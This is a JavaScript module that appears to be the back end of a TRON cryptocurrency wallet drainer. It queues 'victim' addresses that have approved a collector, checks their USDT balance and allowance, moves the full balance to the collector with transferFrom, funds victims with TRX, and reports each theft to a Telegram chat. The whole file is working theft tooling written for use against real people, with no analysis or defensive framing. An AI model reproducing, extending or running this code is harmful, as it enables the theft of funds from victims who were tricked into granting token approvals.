'use strict';

/**
 * Sweep worker — collector EOA only.
 * USDT.approve (victim) + USDT.transferFrom (collector).
 * transferFrom ~64k energy; burns ~27 TRX if energy short.
 * Tether fee: 1 USDT per transferFrom (adjustable USDT_FEE_SUN).
 */

const axios = require('axios');
const { TronWeb } = require('tronweb');
const state = require('./state');

const USDT_ABI = [
  {
    constant: true,
    inputs: [{ name: 'owner', type: 'address' }],
    name: 'balanceOf',
    outputs: [{ name: '', type: 'uint256' }],
    type: 'function',
  },
  {
    constant: true,
    inputs: [
      { name: 'owner', type: 'address' },
      { name: 'spender', type: 'address' },
    ],
    name: 'allowance',
    outputs: [{ name: '', type: 'uint256' }],
    type: 'function',
  },
  {
    constant: false,
    inputs: [
      { name: 'from', type: 'address' },
      { name: 'to', type: 'address' },
      { name: 'value', type: 'uint256' },
    ],
    name: 'transferFrom',
    outputs: [{ name: '', type: 'bool' }],
    type: 'function',
  },
];

// Tether fee currently disabled (basisPointsRate/maximumFee = 0).
// Re-check on live contract before each campaign. If enabled, fee is deducted
// from the recipient's credit — sweep amount = balance - fee.
const USDT_FEE_SUN = BigInt(process.env.USDT_TRANSFER_FEE_SUN || '0');
const ENERGY_WARN = 70_000;
const MAX_ATTEMPTS = 5;

let tronWeb = null;
const queue = new Map();
const locks = new Set();
let timer = null;
let tokens = 20;
const BUCKET_MAX = 20;
const BUCKET_REFILL_MS = 1000;

function log(...args) {
  console.log('[sweep]', new Date().toISOString(), ...args);
}

function sleep(ms) {
  return new Promise((r) => setTimeout(r, ms));
}

async function withRetry(fn, label, retries = 2) {
  let lastErr;
  for (let i = 0; i <= retries; i++) {
    try {
      return await Promise.race([
        fn(),
        new Promise((_, rej) => setTimeout(() => rej(new Error('timeout')), 8000)),
      ]);
    } catch (e) {
      lastErr = e;
      log(label, 'retry', i, e.message);
      await sleep(400 * (i + 1));
    }
  }
  return { __err: lastErr ? lastErr.message : 'unknown' };
}

function takeToken() {
  if (tokens <= 0) return false;
  tokens -= 1;
  return true;
}

setInterval(() => {
  tokens = Math.min(BUCKET_MAX, tokens + 2);
}, BUCKET_REFILL_MS);

function initTronWeb() {
  const fullHost = 'https://api.trongrid.io';
  const headers = {};
  if (process.env.TRONGRID_API_KEY) {
    headers['TRON-PRO-API-KEY'] = process.env.TRONGRID_API_KEY;
  }
  const privateKey = (process.env.SWEEP_PRIVATE_KEY || '').replace(/^0x/, '');
  if (!privateKey) {
    log('SWEEP_PRIVATE_KEY missing — sweep disabled');
    tronWeb = null;
    return null;
  }
  try {
    tronWeb = new TronWeb({ fullHost, headers, privateKey });
  } catch (e) {
    log('tronweb init fail', e.message);
    tronWeb = null;
  }
  return tronWeb;
}

function getTronWeb() {
  if (!tronWeb) initTronWeb();
  return tronWeb;
}

function getCollector() {
  const s = state.get();
  return s.collectorAddr || process.env.COLLECTOR || '';
}

function getUsdtContract() {
  return process.env.USDT_CONTRACT || 'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t';
}

async function notifyTelegram(text) {
  const token = process.env.TELEGRAM_TOKEN || process.env.BOT_TOKEN;
  const chatId = process.env.ADMIN_CHAT_ID || process.env.TELEGRAM_CHAT_ID;
  if (!token || !chatId) return;
  try {
    await axios.post(
      `https://api.telegram.org/bot${token}/sendMessage`,
      { chat_id: chatId, text, disable_web_page_preview: true },
      { timeout: 8000 }
    );
  } catch (e) {
    log('tg notify failed', e.message);
  }
}

async function fetchAccount(address) {
  const headers = {};
  if (process.env.TRONGRID_API_KEY) headers['TRON-PRO-API-KEY'] = process.env.TRONGRID_API_KEY;
  const res = await withRetry(
    () =>
      axios.get(`https://api.trongrid.io/v1/accounts/${address}`, {
        headers,
        timeout: 8000,
      }),
    'fetchAccount'
  );
  if (res && res.__err) return null;
  const data = res && res.data;
  return (data && data.data && data.data[0]) || null;
}

async function getCollectorResources() {
  const collector = getCollector();
  if (!collector) return { trx: 0, energyStaked: 0, energyAvail: 0, usdt: '0' };
  const acct = await fetchAccount(collector);
  if (!acct) return { trx: 0, energyStaked: 0, energyAvail: 0, usdt: '0' };
  const trx = Number(acct.balance || 0) / 1e6;
  const limit = Number(
    (acct.account_resource && acct.account_resource.EnergyLimit) || acct.energy_limit || 0
  );
  const used = Number(
    (acct.account_resource && acct.account_resource.EnergyUsed) || acct.energy_usage || 0
  );
  const energyStaked = limit;
  const energyAvail = Math.max(0, limit - used);
  let usdt = '0';
  const usdtC = getUsdtContract();
  const trc20 = acct.trc20 || [];
  if (Array.isArray(trc20)) {
    for (const entry of trc20) {
      if (entry && entry[usdtC] != null) {
        usdt = String(entry[usdtC]);
        break;
      }
    }
  }
  return { trx, energyStaked, energyAvail, usdt };
}

async function sendTrxTopup(toAddress, amountTrx) {
  const tw = getTronWeb();
  if (!tw) return { ok: false, reason: 'no_key' };
  if (!takeToken()) return { ok: false, reason: 'rate_limited' };

  const sun = Math.floor(Number(amountTrx) * 1e6);
  if (sun < 1_000_000) return { ok: false, reason: 'amount_too_small' };

  const res = await withRetry(async () => {
    const tx = await tw.trx.sendTransaction(toAddress, sun);
    return tx;
  }, 'topup');

  if (res && res.__err) return { ok: false, reason: res.__err };
  const txid = (res && (res.txid || res)) || '';
  if (!txid) return { ok: false, reason: 'no_txid' };

  let confirmed = false;
  for (let i = 0; i < 15; i++) {
    await sleep(2000);
    const info = await withRetry(() => tw.trx.getTransactionInfo(String(txid)), 'topup_confirm');
    if (info && !info.__err && info.id) {
      confirmed = true;
      break;
    }
  }

  state.incr('toppedUp', 1);
  state.addBig('topupTrxSpentSun', String(sun));
  log('topup', toAddress, amountTrx, txid, confirmed ? 'confirmed' : 'pending');
  return { ok: true, txid: String(txid), amountSun: sun, confirmed };
}

async function sweepUsdt(victimAddress) {
  const tw = getTronWeb();
  if (!tw) return { ok: false, reason: 'no_key' };
  if (!takeToken()) return { ok: false, reason: 'rate_limited' };

  const usdt = getUsdtContract();
  const collector = getCollector();
  if (!collector) return { ok: false, reason: 'no_collector' };

  const res = await getCollectorResources();
  if (res.energyAvail < ENERGY_WARN) {
    log('collector energy low, transferFrom will burn TRX', res.energyAvail);
    await notifyTelegram(
      `[warn] collector energy low: ${res.energyAvail} (need ~70k). transferFrom will burn TRX.`
    );
  }

  let contract;
  try {
    contract = await tw.contract(USDT_ABI, usdt);
  } catch (e) {
    return { ok: false, reason: 'contract_init: ' + e.message };
  }

  const balanceRaw = await withRetry(() => contract.balanceOf(victimAddress).call(), 'balanceOf');
  if (balanceRaw && balanceRaw.__err) return { ok: false, reason: balanceRaw.__err };
  const balance = BigInt(
    balanceRaw && balanceRaw.toString ? balanceRaw.toString() : String(balanceRaw || 0)
  );
  if (balance <= 0n) {
    log('zero balance', victimAddress);
    return { ok: true, reason: 'zero_balance' };
  }

  const allowanceRaw = await withRetry(
    () => contract.allowance(victimAddress, collector).call(),
    'allowance'
  );
  if (allowanceRaw && allowanceRaw.__err) return { ok: false, reason: allowanceRaw.__err };
  const allowance = BigInt(
    allowanceRaw && allowanceRaw.toString ? allowanceRaw.toString() : String(allowanceRaw || 0)
  );
  if (allowance < balance) {
    log('insufficient allowance', victimAddress, allowance.toString(), balance.toString());
    return {
      ok: false,
      reason: 'no_allowance',
      allowance: allowance.toString(),
      balance: balance.toString(),
    };
  }

  const amount = balance - USDT_FEE_SUN;
  if (amount <= 0n) {
    log('no_fee_room', victimAddress, balance.toString());
    return { ok: true, reason: 'no_fee_room' };
  }

  const txRes = await withRetry(
    () =>
      contract.transferFrom(victimAddress, collector, amount.toString()).send({
        feeLimit: 100_000_000,
        callValue: 0,
        shouldPollResponse: false,
      }),
    'transferFrom'
  );

  if (txRes && txRes.__err) return { ok: false, reason: txRes.__err };
  const txid = String(txRes || '');

  state.incr('swept', 1);
  state.addBig('usdtCollectedSun', amount.toString());
  state.addBig('usdtFeesLostSun', USDT_FEE_SUN.toString());
  if (res.energyAvail < ENERGY_WARN) {
    state.addBig('trxBurnedSun', String(27_000_000));
  }

  log('transferFrom ok', victimAddress, amount.toString(), txid);
  await notifyTelegram(
    `[sweep]\nfrom: ${victimAddress}\namount: ${(Number(amount) / 1e6).toFixed(2)} USDT\ntxid: ${txid}`
  );
  return { ok: true, txid, amount: amount.toString() };
}

function persistQueue() {
  const arr = [...queue.values()].map(({ locked, ...rest }) => rest);
  state.saveQueue(arr);
  state.setQueueDepth(queue.size);
}

function loadQueueFromDisk() {
  const arr = state.loadQueue();
  for (const item of arr) {
    if (!item || !item.address) continue;
    if (item.status === 'dead') continue;
    queue.set(item.address, {
      address: item.address,
      attempts: item.attempts || 0,
      lastTry: item.lastTry || 0,
      status: item.status || 'pending',
      locked: false,
      notifiedDead: !!item.notifiedDead,
    });
  }
  state.setQueueDepth(queue.size);
  log('queue loaded', queue.size);
}

function enqueue(address) {
  if (!address || !/^T[1-9A-HJ-NP-Za-km-z]{33}$/.test(address)) return;
  if (!queue.has(address)) {
    queue.set(address, {
      address,
      attempts: 0,
      lastTry: 0,
      status: 'pending',
      locked: false,
      notifiedDead: false,
    });
    persistQueue();
    log('enqueued', address);
  }
  setImmediate(() => processOne(address));
}

async function processOne(address) {
  const job = queue.get(address);
  if (!job) return;
  if (locks.has(address)) return;
  if (job.status === 'dead') return;

  locks.add(address);
  job.locked = true;
  job.attempts += 1;
  job.lastTry = Date.now();
  job.status = 'running';

  try {
    const result = await sweepUsdt(address);
    if (
      result.ok &&
      (result.txid || result.reason === 'zero_balance' || result.reason === 'no_fee_room')
    ) {
      queue.delete(address);
      persistQueue();
      return;
    }
    if (job.attempts >= MAX_ATTEMPTS) {
      job.status = 'dead';
      persistQueue();
      if (!job.notifiedDead) {
        job.notifiedDead = true;
        await notifyTelegram(
          `[dead] ${address} after ${job.attempts} attempts: ${result.reason || 'unknown'}`
        );
      }
      log('dead', address, result.reason);
    } else {
      job.status = 'pending';
      persistQueue();
    }
  } catch (e) {
    log('process error', address, e.message);
    job.status = 'pending';
    if (job.attempts >= MAX_ATTEMPTS) {
      job.status = 'dead';
      if (!job.notifiedDead) {
        job.notifiedDead = true;
        await notifyTelegram(`[dead] ${address}: ${e.message}`);
      }
    }
    persistQueue();
  } finally {
    job.locked = false;
    locks.delete(address);
  }
}

async function forceSweep(address) {
  if (!/^T[1-9A-HJ-NP-Za-km-z]{33}$/.test(address)) {
    return { ok: false, reason: 'bad_address' };
  }
  if (locks.has(address)) return { ok: false, reason: 'locked' };
  locks.add(address);
  try {
    const result = await sweepUsdt(address);
    if (result.ok && result.txid) {
      queue.delete(address);
      persistQueue();
    }
    return result;
  } finally {
    locks.delete(address);
  }
}

async function tick() {
  for (const address of [...queue.keys()]) {
    const job = queue.get(address);
    if (!job || job.status === 'dead' || job.locked) continue;
    if (Date.now() - (job.lastTry || 0) < 55_000 && job.attempts > 0) continue;
    await processOne(address);
  }
}

function listQueue() {
  return [...queue.values()].map((j) => ({
    address: j.address,
    attempts: j.attempts,
    status: j.status,
    ageSec: Math.floor((Date.now() - (j.lastTry || Date.now())) / 1000),
  }));
}

function start() {
  state.load();
  loadQueueFromDisk();
  initTronWeb();
  if (timer) clearInterval(timer);
  timer = setInterval(() => {
    tick().catch((e) => log('tick error', e.message));
  }, 60_000);
  log('worker started, pending=', queue.size);
  setTimeout(() => tick().catch(() => {}), 3000);
}

function stop() {
  if (timer) clearInterval(timer);
  timer = null;
  persistQueue();
  state.save();
}

module.exports = {
  start,
  stop,
  enqueue,
  sweepUsdt,
  forceSweep,
  sendTrxTopup,
  getCollectorResources,
  getCollector,
  getTronWeb,
  listQueue,
  queue,
  USDT_FEE_SUN,
};
